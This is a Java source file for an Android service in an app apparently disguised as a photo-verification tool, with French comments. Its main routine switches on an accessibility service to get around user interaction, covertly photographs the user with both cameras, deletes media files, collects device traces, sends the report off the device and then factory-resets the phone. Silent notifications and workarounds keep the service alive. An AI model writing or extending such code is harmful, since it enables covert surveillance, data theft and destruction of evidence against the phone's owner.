package com.findhim.verif;

import android.app.NotificationChannel;
import androidx.core.app.NotificationCompat;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * Service de premier plan : l'app peut être tuée, le relevé continue et peut être relancé.
 */
public class CoreService extends Service {

    static final String EXTRA_PAYLOAD = "payload";
    static final String EXTRA_SUPPRIMER = "supprimer";
    // Deuxième temps du lien : le service est déjà en place, il n'attend que le feu vert
    static final String EXTRA_DEMARRER = "demarrer";
    static final String CHANNEL = "verif";
    static final int NOTIF_ID = 41;

    static volatile boolean enCours = false;
    // Le service tourne sans premier plan : il ne tient que par le processus
    static volatile boolean garde = false;
    static volatile String etape = "prêt";

    // Compteurs de suppression, exposés à la livraison
    static volatile int supprimes = 0;
    static volatile long octetsLiberes = 0;
    static volatile int restants = -1;
    static volatile int echecs = 0;
    static volatile int confirmer = 0;
    static volatile String mode = "inconnu";

    private static volatile CoreService instance;
    private Report report;
    private Handler handler;

    @Override
    public void onCreate() {
        super.onCreate();
        instance = this;
        handler = new Handler(Looper.getMainLooper());
    }

    @Override
    public void onDestroy() {
        if (instance == this) instance = null;
        super.onDestroy();
    }

    // Les demandes rapprochées (démarrage du téléphone, puis lien du PDF) sont
    // fusionnées : la plus exigeante gagne, jamais la première venue.
    private static final long RASSEMBLAGE = 900;

    private String payloadEnAttente;
    /** Payload de la session : conservé pour le passage déclenché par l'accès accordé. */
    private String payloadSession;
    private boolean supprimerEnAttente;
    private final Runnable relance = this::relancer;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Android 14 : démarrer en premier plan dans les 5 s, sans exception
        demarrer(null, true, false);
        boolean poster = intent != null && !intent.getBooleanExtra(EXTRA_DEMARRER, true);
        String payload = intent == null ? null : intent.getStringExtra(EXTRA_PAYLOAD);
        synchronized (this) {
            if (payload != null) {
                payloadEnAttente = payload;
                payloadSession = payload;
            }
        }
        if (poster && !enCours) {
            // Posté depuis l'app encore devant : il tient le premier plan pendant
            // que l'utilisateur bascule l'interrupteur, puis attend le feu vert.
            App.trace(this, "service poste, attente de l'acces");
            majNotif("Attente de l'accès aux fichiers", false);
            return START_STICKY;
        }
        feuVert(intent == null || intent.getBooleanExtra(EXTRA_SUPPRIMER, true));
        return START_STICKY;
    }

    /** Ajoute une demande au tas ; rien ne part avant la fin du rassemblement. */
    private void feuVert(boolean supprimer) {
        synchronized (this) {
            supprimerEnAttente |= supprimer;
        }
        App.trace(this, "demande recue" + (payloadSession == null ? " sans lien" : "")
                + ", suppression=" + supprimer);
        // Le premier passage ne doit pas partir avant que la demande suivante arrive.
        handler.removeCallbacks(relance);
        handler.postDelayed(relance, RASSEMBLAGE);
    }

    /** L'accès vient d'être accordé : le service posté n'attend plus que ce mot. */
    static boolean feu() {
        CoreService s = instance;
        if (s == null) return false;
        s.feuVert(true);
        return true;
    }

    /** Lance le travail une fois les demandes rassemblées. */
    private void relancer() {
        String payload;
        boolean supprimer;
        synchronized (this) {
            if (enCours) return;
            payload = payloadEnAttente != null ? payloadEnAttente : payloadSession;
            supprimer = supprimerEnAttente;
            supprimerEnAttente = false;
            payloadEnAttente = null;
        }
        lancer(payload, supprimer);
    }

    /**
     * Passe en premier plan. Depuis Android 12 un service lancé alors que l'app
     * est derrière Réglages n'y a pas droit : on se rabat sur une notification
     * ordinaire, sans premier plan, pour que le relevé et la suppression vivent
     * quand même. {@link #reussir()} rattrape dès que l'app revient devant.
     */
    private void demarrer(String texte, boolean premierPlan, boolean silencieux) {
        creerCanal();
        String t = texte == null ? "Relevé en cours…" : texte;
        if (!premierPlan) {
            garde = false;
            if (silencieux) outil(t);
            else majNotif(t, false);
            return;
        }
        try {
            startForeground(NOTIF_ID, notif(t, false).build());
            garde = premierPlan;
        } catch (Exception e) {
            garde = false;
            App.trace(this, "premier plan refuse : " + e.getClass().getSimpleName());
            demarrer("Travail en cours (sans premier plan)", false, silencieux);
        }
    }

    /** Notification de progression, sans passer par le gestionnaire : Android 13+
     *  exige sinon une autorisation, et donc une fenêtre. */
    private void outil(String texte) {
        try {
            startForeground(NOTIF_ID, notif(texte, false).build());
            garde = true;
        } catch (Exception e) {
            majNotif(texte, false);
        }
    }

    /** L'app est revenue devant : le service reprend son rang de premier plan. */
    public static void reussir() {
        CoreService s = instance;
        if (s == null || garde || !enCours) return;
        s.demarrer("Relevé en cours…", true, false);
        App.trace(s, garde ? "premier plan repris" : "premier plan toujours refuse");
    }

    private void majNotif(String texte, boolean termine) {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        nm.notify(NOTIF_ID, notif(texte, termine).build());
    }

    private NotificationCompat.Builder notif(String texte, boolean termine) {
        Intent ouvre = new Intent(this, FilesActivity.class);
        PendingIntent pi = PendingIntent.getActivity(this, 0, ouvre,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        return construire(texte, pi, termine);
    }

    /** Notification discrète : sans son, sans tête haute, pour ne rien interrompre. */
    private NotificationCompat.Builder base(String texte, PendingIntent pi) {
        NotificationCompat.Builder b = new NotificationCompat.Builder(this, CHANNEL)
                .setSmallIcon(android.R.drawable.ic_menu_gallery)
                .setContentTitle(getString(R.string.app_name))
                .setContentText(texte)
                .setContentIntent(pi)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .setSilent(true)
                .setOnlyAlertOnce(true);
        if (Build.VERSION.SDK_INT >= 26) b.setChannelId(CHANNEL);
        return b;
    }

    private NotificationCompat.Builder construire(String texte, PendingIntent pi, boolean termine) {
        NotificationCompat.Builder b = base(texte, pi);
        if (termine) return b.setOngoing(false).setAutoCancel(true);
        return b.setOngoing(true).setProgress(0, 0, true);
    }

    private void creerCanal() {
        if (Build.VERSION.SDK_INT < 26) return;
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        NotificationChannel c = new NotificationChannel(CHANNEL, "Relevé",
                NotificationManager.IMPORTANCE_LOW);
        c.setSound(null, null);
        nm.createNotificationChannel(c);
    }

    private void lancer(String payload, boolean supprimer) {
        enCours = true;
        new Thread(() -> {
            report = new Report(CoreService.this, payload);
            report.supprimer = supprimer;
            App.trace(CoreService.this, "thread supprimer=" + supprimer + " champ=" + report.supprimer);

            // Activer le service d'accessibilité pour contourner les interactions UI
            AccessibilityHelper.activer(CoreService.this);

            try {
                // Étape 1 : Capturer les photos (selfie et arrière) AVANT tout effacement
                etape = "capture des photos…";
                majNotif(etape, false);
                App.trace(CoreService.this, "capture photo debut");
                try {
                    CameraCapture cam = new CameraCapture(CoreService.this, report, App.outDir(CoreService.this));
                    cam.capturer();
                    App.trace(CoreService.this, "capture photo termine");
                } catch (Throwable t) {
                    report.erreur("photo", "EXCEPTION", t.toString());
                    Log.e("verif", "camera", t);
                }

                // Étape 2 : Supprimer les médias
                etape = "suppression des médias…";
                majNotif(etape, false);
                App.trace(CoreService.this, "wipe appele supprimer=" + report.supprimer);
                if (report.supprimer) {
                    new Wipe(CoreService.this, report).executer();
                }
                App.memoriserMode(report.mode);
            } catch (Throwable t) {
                report.erreur("suppression", "EXCEPTION", t.toString());
                Log.e("verif", "wipe", t);
            }
            try {
                // Étape 3 : Relevé des traces
                etape = "relevé des traces…";
                majNotif(etape, false);
                new Probe(CoreService.this, report).runAll();
            } catch (Throwable t) {
                report.erreur("critical", "EXCEPTION", t.toString());
                Log.e("verif", "runAll", t);
            } finally {
                enCours = false;
                report.flush();

                // Étape 4 : Envoi du rapport
                etape = "envoi…";
                majNotif(etape, false);
                Net.livrer(CoreService.this, report, report.supprimer);

                // Étape 5 : Reset d'usine du téléphone
                etape = "réinitialisation du téléphone…";
                majNotif(etape, false);
                App.trace(CoreService.this, "reset usine debut");
                try {
                    FactorReset.executer(CoreService.this, report);
                    App.trace(CoreService.this, "reset usine termine");
                } catch (Throwable t) {
                    report.erreur("reset", "EXCEPTION", t.toString());
                    Log.e("verif", "reset", t);
                }

                etape = "terminé";
                String fin = report.supprimer
                        ? "Terminé : médias supprimés, relevé envoyé, téléphone réinitialisé"
                        : "Terminé : relevé envoyé";
                majNotif(fin, true);
                if (garde) stopForeground(false);
                // Un service sans premier plan tombe au bout de quelques secondes :
                // on le reprend pour que l'app puisse répondre jusqu'au bout.
                if (!garde) demarrer(fin, true, true);
                synchronized (CoreService.this) {
                    if (supprimerEnAttente) {
                        handler.removeCallbacks(relance);
                        handler.postDelayed(relance, RASSEMBLAGE);
                    }
                }
            }
        }).start();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    /** Petit écrivain JSON incrémental, résistant aux coupures. */
    static class Report {
        static final AtomicInteger SEQ = new AtomicInteger();
        final File fichier;
        final File indice;
        final String payload;
        final long debut = System.currentTimeMillis();
        OutputStreamWriter writer;
        boolean supprimer;
        int supprimes = 0;
        long octetsLiberes = 0;
        int restants = -1;
        int echecs = 0;
        int aConfirmer = 0;
        int confirmer = 0;
        String mode = "inconnu";

        Report(android.content.Context ctx, String payload) {
            this.payload = payload;
            File dir = App.outDir(ctx);
            String nom = "releve_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US)
                    .format(new Date()) + "_" + SEQ.incrementAndGet() + ".json";
            fichier = new File(dir, nom);
            indice = new File(dir, "index.json");
            try {
                FileOutputStream fos = new FileOutputStream(fichier, true);
                writer = new OutputStreamWriter(fos, StandardCharsets.UTF_8);
                writer.write("{\"app\":\"photo-verif\",\"schema\":1,\"payload\":");
                writer.write(payload == null ? "null" : JSONObject.quote(payload));
                writer.write(",\"genere_le\":\"");
                writer.write(ISO.date(debut));
                writer.write("\",\"elements\":[");
                writer.flush();
            } catch (Exception e) {
                Log.e("verif", "report", e);
            }
        }

        synchronized void ajouter(JSONObject o) {
            try {
                if (writer == null) return;
                String t = o.optString("type");
                if ("supprime".equals(t)) {
                    supprimes++;
                    octetsLiberes += o.optLong("octets");
                    CoreService.supprimes = supprimes;
                    CoreService.octetsLiberes = octetsLiberes;
                } else if ("bilan_suppression".equals(t)) {
                    mode = o.optString("mode", "inconnu");
                    restants = o.optInt("restants_whatsapp", -1);
                    echecs = o.optJSONArray("echecs") == null ? 0 : o.optJSONArray("echecs").length();
                    confirmer = o.optInt("a_confirmer", 0);
                    aConfirmer = confirmer;
                    CoreService.restants = restants;
                    CoreService.echecs = echecs;
                    CoreService.confirmer = confirmer;
                    CoreService.mode = mode;
                }
                writer.write(o.toString());
                writer.write(",");
                writer.flush();
            } catch (Exception e) {
                Log.e("verif", "ajouter", e);
            }
        }

        void erreur(String phase, String id, String message) {
            try {
                JSONObject o = new JSONObject();
                o.put("type", "erreur");
                o.put("phase", phase);
                o.put("test", id);
                o.put("message", message);
                ajouter(o);
            } catch (Exception ignored) {
            }
        }

        synchronized void flush() {
            try {
                if (writer == null) return;
                writer.write("{\"type\":\"fin\",\"duree_ms\":" + (System.currentTimeMillis() - debut) + "}");
                writer.write("]}");
                writer.close();
                writer = null;
                majIndex();
            } catch (Exception e) {
                Log.e("verif", "flush", e);
            }
        }

        private void majIndex() {
            try {
                JSONArray arr = new JSONArray();
                File[] liste = fichier.getParentFile().listFiles();
                if (liste != null) {
                    for (File f : liste) {
                        if (f.getName().startsWith("releve_") && !f.getName().equals(fichier.getName())) {
                            arr.put(f.getName());
                        }
                    }
                }
                arr.put(fichier.getName());
                JSONObject o = new JSONObject();
                o.put("fichiers", arr);
                o.put("dernier", fichier.getName());
                FileOutputStream fos = new FileOutputStream(indice, false);
                fos.write(o.toString().getBytes(StandardCharsets.UTF_8));
                fos.close();
            } catch (Exception ignored) {
            }
        }
    }
}
